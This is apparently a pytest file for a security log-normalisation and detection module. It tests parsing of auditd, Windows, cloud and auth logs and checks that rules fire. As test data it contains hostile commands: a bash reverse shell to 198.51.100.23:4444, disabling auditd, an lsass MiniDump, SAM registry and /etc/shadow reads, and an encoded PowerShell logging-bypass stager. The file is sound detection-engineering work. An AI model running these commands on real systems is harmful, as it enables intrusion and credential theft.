"""v10 (Claude): log-source-agnostic onboarding (ocsf.py). Invariants
over the bundled sample lines in six real public formats."""

from __future__ import annotations

from pathlib import Path

from umbra_val import ocsf
from umbra_val.source_map import SCENARIOS, capability, capability_from

S = Path(ocsf.__file__).parent / "samples"


def _t(name):
    return (S / name).read_text()


def test_every_sample_parses_and_bad_lines_are_counted_not_guessed():
    for name in ocsf.SAMPLES:
        n = ocsf.normalise(_t(name))
        assert n["events"], name
    web = ocsf.normalise(_t("web_access.log"))
    assert web["unparsed_lines"] == [6]  # the junk line, reported


def test_format_detection_is_exclusive():
    for name in ocsf.SAMPLES:
        n = ocsf.normalise(_t(name))
        assert len(n["formats"]) == 1, (name, n["formats"])


def test_auditd_joins_records_and_hex_decodes_execve():
    ev = [e for e in ocsf.normalise(_t("auditd.log"))["events"] if e["class_uid"] == 1007]
    cmds = [e["cmd_line"] for e in ev]
    assert "auditctl -e 0" in cmds
    assert "bash -c bash -i >& /dev/tcp/198.51.100.23/4444 0>&1" in cmds


def test_rule_pass_uses_the_scored_rule_tables():
    hits = {(h["source_format"], h["sub"]) for h in
            ocsf.rule_pass(ocsf.normalise(_t("auditd.log"))["events"])}
    assert ("auditd", "T1685.004") in hits and ("auditd", "T1003.008") in hits
    k8s = ocsf.rule_pass(ocsf.normalise(_t("k8s_audit.log"))["events"])
    assert [h["sub"] for h in k8s] == ["T1003.008"]  # kubectl exec into a pod


def test_cloudtrail_api_level_impair_only_on_success():
    hits = ocsf.rule_pass(ocsf.normalise(_t("cloudtrail.json"))["events"])
    assert sorted(h["sub"] for h in hits) == ["T1685.002", "T1686.001"]
    assert all(h["user"] == "ops-anna" for h in hits)  # dev-bob's AccessDenied is not a hit


def test_onboarding_turns_on_only_supported_modules():
    web = ocsf.onboard(_t("web_access.log"))
    assert web["agent_modules_on"] == [] and "4002" in web["collected_no_detector"]
    ct = ocsf.onboard(_t("cloudtrail.json"))
    assert "Impair Defenses" in ct["agent_modules_on"] and ct["api_level_rules"]
    aud = ocsf.onboard(_t("auditd.log"))
    assert "process.cmd_line" in aud["profile"]["attrs"]
    assert aud["detectors_runnable"] > ct["detectors_runnable"]


def test_capability_from_matches_named_profiles():
    for name, srcs in SCENARIOS.items():
        from umbra_val.source_map import SOURCE_PROFILES
        cl, at = set(), set()
        for s in srcs:
            cl |= SOURCE_PROFILES[s]["classes"]
            at |= SOURCE_PROFILES[s]["attrs"]
        a, b = capability(srcs), capability_from(cl, at)
        assert a["detectors_runnable"] == b["detectors_runnable"], name


def test_sample_report_deterministic():
    assert ocsf.sample_report() == ocsf.sample_report()


def test_receipt_metrics_from_raw_sequence_numbers():
    t = _t("auditd.log")
    m = ocsf.receipt_metrics(t)
    (k, row), = m.items()
    assert k.startswith("auditd|") and row["vol_log_events"] == 6
    fwd = "\n".join(ln for ln in t.splitlines() if ":4151)" not in ln)
    row2 = ocsf.receipt_metrics(t, fwd)[k]
    assert row2["fwd_log_events"] == 5 and row2["recon_missing_interior"] == 1
    ios = ocsf.receipt_metrics(_t("cisco_ios.log"))
    assert list(ios.values())[0] == {"vol_log_events": 5, "seq_gap_max": 0}
    assert ocsf.receipt_metrics(_t("web_access.log")) == {}  # no sequence numbers


def test_windows_xml_lsass_join_anchor_and_procdump_twin_silent():
    hits = ocsf.rule_pass(ocsf.normalise(_t("win_events.xml"))["events"])
    lsass = [h for h in hits if h["sub"] == "T1003.001"]
    assert [h["detector"] for h in lsass] == ["rule_lsass_tool"]  # EID 1 + EID 10 joined
    assert all(h["user"] == "kim" for h in lsass)  # it-adm's procdump twin: no hit
    assert {"T1003.002", "T1685.001"} <= {h["sub"] for h in hits}


def test_lsass_access_needs_a_process_access_source():
    aud = ocsf.onboard(_t("auditd.log"))
    assert "rule_lsass_tool" in aud["gaps"] or "rule_lsass_access" in aud["gaps"]
    win = ocsf.onboard(_t("win_events.xml"))
    assert "process_access" in win["profile"]["attrs"]
    assert "rule_lsass_tool" not in win["gaps"]


def test_okta_signins_and_unmapped_events_counted():
    n = ocsf.normalise(_t("okta.json"))
    assert [e["status"] for e in n["events"]] == ["failure", "failure", "success"]
    assert n["unparsed_lines"] == [4]


def test_every_perimeter_detector_has_a_named_input():
    from umbra_val.perimeter import _det_table
    mapped = set().union(*ocsf.PERIM_NEEDS.values())
    assert mapped == {d["id"] for d in _det_table()}


def test_web_access_feeds_the_perimeter_waf_detectors():
    o = ocsf.onboard(_t("web_access.log"))
    assert o["perimeter_detectors_runnable"] == 4 and o["perimeter_modules_on"] == ["Reconnaissance"]
    w = ocsf.web_to_perimeter(ocsf.normalise(_t("web_access.log"))["events"])
    scan = w["net:203.0.113.0/24|2026-12-01"]
    assert scan["features"]["waf_vuln"] == 2 and scan["raw_scores"]["P_WAF_VULN"] > 0
    crawl = w["net:66.249.66.0/24|2026-12-01"]
    assert crawl["raw_scores"]["P_WAF_VULN"] == 0 and crawl["features"]["claimed_crawler_ua"] == 2


def test_sub_pairs_per_source_are_subsets_and_combined_is_full():
    from umbra_val import ocsf as O
    r = O.sample_report()
    tot = None
    for name, v in r["per_source"].items():
        got, tot = map(int, v["sub_pairs"].split("/"))
        assert 0 <= got <= tot, name
    assert r["per_source"]["web_access.log"]["sub_pairs"].startswith("0/")
    got, tot = map(int, r["combined"]["sub_pairs"].split("/"))
    assert got == tot


def test_sub_pairs_table_reads_the_scored_maps():
    from umbra_val import ocsf as O
    from umbra_val.coverage_maps import API_MAP
    t = O.sub_pairs_by_detector()
    assert {s for _t, s in t["rare_api"]} == {e["sub"] for e in API_MAP.values()}
    assert ("Credential Access", "T1003.001") in t["rule_lsass_tool"]


def _hits(name):
    from pathlib import Path
    from umbra_val import ocsf as O
    t = (Path(O.__file__).parent / "samples" / name).read_text()
    return O.normalise(t), sorted((h["sub"], h["line"]) for h in O.rule_pass(O.normalise(t)["events"]))


def test_linux_auth_sudo_rules_fire_and_twins_do_not():
    norm, hits = _hits("linux_auth.log")
    assert norm["formats"] == {"linux_auth": 7}
    assert norm["unparsed_lines"] == [8]  # the CRON line is counted, not guessed
    assert hits == [("T1003.008", 5), ("T1685.004", 6)]  # status auditd (line 7) is the twin


def test_gcp_delete_sink_success_only():
    _norm, hits = _hits("gcp_audit.json")
    assert hits == [("T1685.002", 3)]  # line 2 is the same call, PERMISSION_DENIED


def test_ecs_wevtutil_disable_fires_and_query_twin_does_not():
    norm, hits = _hits("ecs_endpoint.json")
    assert set(norm["formats"]) == {"ecs"}
    assert hits == [("T1685.001", 3)]


def test_cef_and_leef_envelopes():
    norm, _h = _hits("cef_firewall.log")
    assert norm["formats"] == {"cef": 4}
    assert norm["unparsed_lines"] == [5]  # no auth word, no request, no dst: counted, not guessed
    classes = sorted(e["class_uid"] for e in norm["events"])
    assert classes == [3002, 4001, 4001, 4002]
    assert {e["day"] for e in norm["events"]} == {"2026-12-01"}
    norm2, _ = _hits("leef_vpn.log")
    assert norm2["formats"] == {"leef": 3}
    st = [e["status"] for e in norm2["events"] if e["class_uid"] == 3002]
    assert st == ["failure", "success"]
    from umbra_val.ocsf import web_to_perimeter
    w = web_to_perimeter(norm["events"])
    assert w["net:203.0.113.0/24|2026-12-01"]["features"].get("waf_vuln") == 1


def test_unparsed_report_groups_unknown_lines_by_shape():
    from umbra_val import ocsf as O
    txt = "\n".join([
        "2026-12-01T10:00:01Z host1 myapp[311]: user=alice action=export rows=1200",
        "2026-12-01T10:00:05Z host1 myapp[311]: user=bob action=export rows=88",
        '{"ts": 1764583200, "actor": "carol", "op": "delete"}',
        "Dec  1 08:05:40 web01 sshd[2290]: Accepted publickey for dana from 10.20.0.14 port 53311 ssh2"])
    r = O.unparsed_report(txt)
    assert r["unparsed"] == 3 and r["formats"] == {"linux_auth": 1}
    assert r["top_unparsed_shapes"][0]["lines"] == 2  # the two app lines share one shape


def test_leef_delimiter_forms():
    """S27: LEEF 2.0 delimiter is one char or x/0x + 1-4 hex digits;
    LEEF 1.0 has no delimiter field and uses tab."""
    from umbra_val import ocsf
    body = "src=1.2.3.4{d}usrName=kim{d}cat=VPN user authentication{d}outcome=Failure"
    cases = [("2.0", "^", "^"), ("2.0", "x5E", "^"), ("2.0", "0x5e", "^"),
             ("2.0", "x009", "\t"), ("2.0", "x7c", "|")]
    for ver, field, d in cases:
        ev = ocsf.parse_leef(f"LEEF:{ver}|Cisco|ASA|9.18|113015|{field}|" + body.format(d=d), 1, 2026)
        assert ev and ev[0]["class_uid"] == 3002 and ev[0]["user"] == "kim" and ev[0]["src_ip"] == "1.2.3.4", field
    ev = ocsf.parse_leef("LEEF:1.0|Cisco|ASA|9.18|113015|" + body.format(d="\t"), 1, 2026)
    assert ev and ev[0]["src_ip"] == "1.2.3.4"


def test_cef_escaped_equals_unescaped():
    """S26: '=' inside a CEF extension value arrives as '\\=' and is decoded."""
    from umbra_val import ocsf
    ev = ocsf.parse_cef(r"CEF:0|F5|ASM|17|200|req|5|request=/a?x\=1 src=1.2.3.4 suser=kim", 1, 2026)
    assert ev and ev[0]["url_path"] == "/a?x=1"


_PAM_SSHD = """Dec 10 06:55:46 lab sshd[100]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=192.0.2.7  user=root
Dec 10 06:55:48 lab sshd[100]: Failed password for root from 192.0.2.7 port 3866 ssh2
Dec 10 06:55:50 lab sshd[100]: Failed password for root from 192.0.2.7 port 3866 ssh2
Dec 10 06:56:01 lab sshd[101]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=192.0.2.8
Jun 14 15:16:01 old sshd(pam_unix)[19939]: authentication failure; logname= uid=0 euid=0 tty=NODEVssh ruser= rhost=198.51.100.4  user=guest"""


def test_pam_failures_counted_once():
    """Real auth logs (loghub OpenSSH / Linux layouts): a pam_unix failure
    and sshd's "Failed password" are one attempt. pid 100: 2 failures, not
    3; pid 101 (pam only, no user): 1, keyed by source; old layout: 1."""
    from umbra_val import ocsf
    from umbra_val.stream import StreamIngest
    norm = ocsf.normalise(_PAM_SSHD)
    assert norm["unparsed_lines"] == []
    agg = ocsf.aggregate(norm["events"])
    assert agg["root|2026-12-10"]["failed_logons"] == 2
    assert agg["192.0.2.8|2026-12-10"]["failed_logons"] == 1
    assert agg["guest|2026-06-14"]["failed_logons"] == 1
    for size in (1, 2, 5):
        s = StreamIngest()
        lines = _PAM_SSHD.splitlines()
        for i in range(0, len(lines), size):
            s.feed(lines[i:i + size])
        s.close()
        assert s.agg.result() == agg, size


def test_auth_to_perimeter_keys_by_source():
    from umbra_val import ocsf
    lines = [f"Dec 10 07:00:{i:02d} lab sshd[{200 + i}]: Failed password for invalid user u{i} from 192.0.2.{i % 3 + 1} port 4000 ssh2"
             for i in range(30)]
    lines.append("Dec 10 07:01:00 lab sshd[300]: Accepted password for u4 from 192.0.2.2 port 4000 ssh2")
    p = ocsf.auth_to_perimeter(ocsf.normalise("\n".join(lines))["events"])
    assert p == {"net:192.0.2.0/24|2026-12-10": {"auth_accounts": 30, "auth_fail": 30, "auth_success": 1}}


def test_win_json_and_lsass_read_mask():
    """Flat Windows JSON (OTRF Security-Datasets layout). lsass handle
    with 0x1000 (svchost, no VM_READ) is not credential access; 0x1010
    is. Sysmon 10 has no user, so it is keyed to its host."""
    from umbra_val import ocsf
    n = ocsf.normalise(open("umbra_core/samples/win_json.json").read())
    # REAL-3 P2: line 5 (PowerShell 800 pipeline details) is now parsed as a
    # script view (the rules read it; aggregates do not count it as an execution)
    assert n["formats"] == {"win_json": 5} and n["unparsed_lines"] == []
    agg = ocsf.aggregate(n["events"])
    # the powershell process (Sysmon 1 ProcessGuid) owns the 0x1010 read
    assert agg["rio|2026-12-01"] == {"logons": 1, "lsass_access": 1, "powershell": 1, "proc_execs": 1}
    assert "host:wks7|2026-12-01" not in agg
    assert not ocsf.lsass_read("0x1000") and not ocsf.lsass_read("0x2000")
    assert ocsf.lsass_read("0x1010") and ocsf.lsass_read("0x1FFFFF") and ocsf.lsass_read("")
    only_svchost = [e for e in n["events"] if e.get("granted_access") != "0x1010"]
    assert "lsass_access" not in ocsf.aggregate(only_svchost).get("rio|2026-12-01", {})
    no_parent = [e for e in n["events"] if not e.get("proc_guid")]
    assert ocsf.aggregate(no_parent)["host:wks7|2026-12-01"] == {"lsass_access": 1}


def test_powershell_logging_wfp_and_encoded_command():
    """4103 Host Application / 4104 script block are read by the rules but
    are not executions; 5156 outbound -> network keyed to the host;
    -enc text is decoded for the rules; rule_pass uses the same lsass
    access-mask rule as the aggregate."""
    import base64, json
    from umbra_val import ocsf
    dump = "rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\temp\\l.dmp full"
    enc = base64.b64encode(dump.encode("utf-16le")).decode()
    base = {"@timestamp": "2026-12-01T10:00:00Z", "Hostname": "WKS9.corp.example"}
    rows = [
        dict(base, Channel="Microsoft-Windows-PowerShell/Operational", SourceName="Microsoft-Windows-PowerShell",
             EventID=4103, AccountName="lin",
             ContextInfo="Severity = Informational\r\n Host Application = powershell.exe -nop -enc " + enc + "\r\n Engine Version = 5.1"),
        dict(base, Channel="Microsoft-Windows-PowerShell/Operational", SourceName="Microsoft-Windows-PowerShell",
             EventID=4104, AccountName="lin", ScriptBlockText="Get-Process | Out-Null"),
        dict(base, Channel="Security", SourceName="Microsoft-Windows-Security-Auditing", EventID=5156,
             Direction="%%14593", SourceAddress="10.0.0.9", DestAddress="203.0.113.5", Application="\\device\\x\\curl.exe"),
        dict(base, Channel="Security", SourceName="Microsoft-Windows-Security-Auditing", EventID=5156,
             Direction="%%14592", SourceAddress="203.0.113.5", DestAddress="10.0.0.9", Application="x"),
        dict(base, Channel="Microsoft-Windows-Sysmon/Operational", SourceName="Microsoft-Windows-Sysmon", EventID=10,
             SourceImage="C:\\Windows\\System32\\svchost.exe", TargetImage="C:\\Windows\\system32\\lsass.exe",
             GrantedAccess="0x1000"),
    ]
    n = ocsf.normalise("\n".join(json.dumps(r) for r in rows))
    assert n["unparsed_lines"] == [4]  # inbound 5156 is not egress
    agg = ocsf.aggregate(n["events"])
    assert "lin|2026-12-01" not in agg  # script text is not an execution
    assert agg["host:wks9|2026-12-01"] == {"distinct_egress_dests": 1, "egress_bytes": 0}
    hits = ocsf.rule_pass(n["events"])
    # svchost 0x1000 is not a read, so the decoded dump stays cmdline-only
    assert [h["detector"] for h in hits if h["sub"] == "T1003.001"] == ["rule_lsass_tool(cmdline only) (decoded -enc)"]
    assert ocsf.decoded_command("powershell -enc !!notbase64!!") == ""


def test_guid_join_any_order_in_batch():
    """Newest-first exports list the lsass handle before the Sysmon 1 that
    started the process; the batch aggregate still joins them."""
    import json
    from umbra_val import ocsf
    rows = [json.loads(l) for l in open("umbra_core/samples/win_json.json")]
    text = "\n".join(json.dumps(r) for r in reversed(rows))
    agg = ocsf.aggregate(ocsf.normalise(text)["events"])
    assert agg["rio|2026-12-01"]["lsass_access"] == 1


def test_dcsync_4662_and_probes():
    """4662 replication request (Elastic DCSync logic): user account fires
    T1003.006, machine account and wrong mask do not. Probes are labelled
    probe_*, never scored."""
    import json, base64
    from umbra_val import ocsf
    g = "%{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"
    base = {"@timestamp": "2026-12-01T10:00:00Z", "Channel": "Security",
            "SourceName": "Microsoft-Windows-Security-Auditing", "EventID": 4662}
    rows = [dict(base, SubjectUserName="eve", AccessMask="0x100", Properties=g),
            dict(base, SubjectUserName="DC01$", AccessMask="0x100", Properties=g),
            dict(base, SubjectUserName="eve", AccessMask="0x10", Properties=g)]
    hits = ocsf.rule_pass(ocsf.normalise("\n".join(json.dumps(r) for r in rows))["events"])
    assert [(h["detector"], h["sub"], h["user"]) for h in hits] == [("rule_cred_dcsync", "T1003.006", "eve")]
    stager = "If($PSVersionTable.PSVersion.Major -ge 3){$x=[Ref].Assembly.GetType('System.Management.Automation.Utils').GetField('cachedGroupPolicySettings','NonPublic,Static')}"
    cmd = "powershell.exe -noP -sta -w 1 -enc " + base64.b64encode(stager.encode("utf-16le")).decode()
    ev = [{"class_uid": 1007, "user": "u", "day": "d", "cmd_line": cmd, "process": "powershell.exe",
           "source_format": "t", "line": 1}]
    assert [h["detector"] for h in ocsf.rule_pass(ev)] == ["probe_ps_logging_bypass (decoded -enc)"]


def test_field_offset_estimate():
    import json
    from umbra_val import ocsf
    rows = []
    for i in range(4):
        img = f"C:\\\\t\\\\p{i}.exe"
        rows.append({"EventID": 1, "SourceName": "Microsoft-Windows-Sysmon", "Image": img,
                     "UtcTime": f"2026-12-02 02:0{i}:00.000"})
        rows.append({"EventID": 4688, "SourceName": "Microsoft-Windows-Security-Auditing",
                     "NewProcessName": img, "TimeCreated": f"2026-12-01 10:0{i}:00.000"})
    est = ocsf.estimate_field_offsets("\n".join(json.dumps(r) for r in rows))
    assert est == {"TimeCreated": {"offset_h": -16.0, "pairs": 4, "agree": 1.0}}


def test_canonical_cmd_and_dash_user():
    """Real 4688 command lines start with a quoted full path; the rule
    tables expect a bare argv0. Windows "-" is no user."""
    from umbra_val import ocsf
    assert ocsf.canonical_cmd('"C:\\windows\\system32\\reg.exe" save HKLM\\sam sam') == "reg.exe save HKLM\\sam sam"
    assert ocsf.canonical_cmd("/usr/bin/cat /etc/shadow") == "cat /etc/shadow"
    ev = [{"class_uid": 1007, "user": "u", "day": "d", "process": "reg.exe", "source_format": "t", "line": 1,
           "cmd_line": '"C:\\windows\\system32\\reg.exe" save HKLM\\sam sam'}]
    assert [(h["detector"], h["sub"]) for h in ocsf.rule_pass(ev)] == [("rule_cred", "T1003.002")]
    assert ocsf._ev(1007, "t", 1, "-", "d")["user"] == ""


def test_sysmon13_registry_autostart():
    import json
    from umbra_val import ocsf
    row = {"SourceName": "Microsoft-Windows-Sysmon", "Channel": "Microsoft-Windows-Sysmon/Operational",
           "EventID": 13, "UtcTime": "2020-09-21 10:00:00.000", "Hostname": "WS1",
           "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
           "TargetObject": "HKU\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"}
    other = dict(row, TargetObject="HKLM\\SOFTWARE\\Classes\\CLSID\\x")
    ev = ocsf.normalise(json.dumps(row) + "\n" + json.dumps(other), 2020)["events"]
    p = [e for e in ev if e.get("persist_kind")]
    assert len(p) == 1 and p[0]["class_uid"] == 1006 and p[0]["process"] == "powershell.exe"
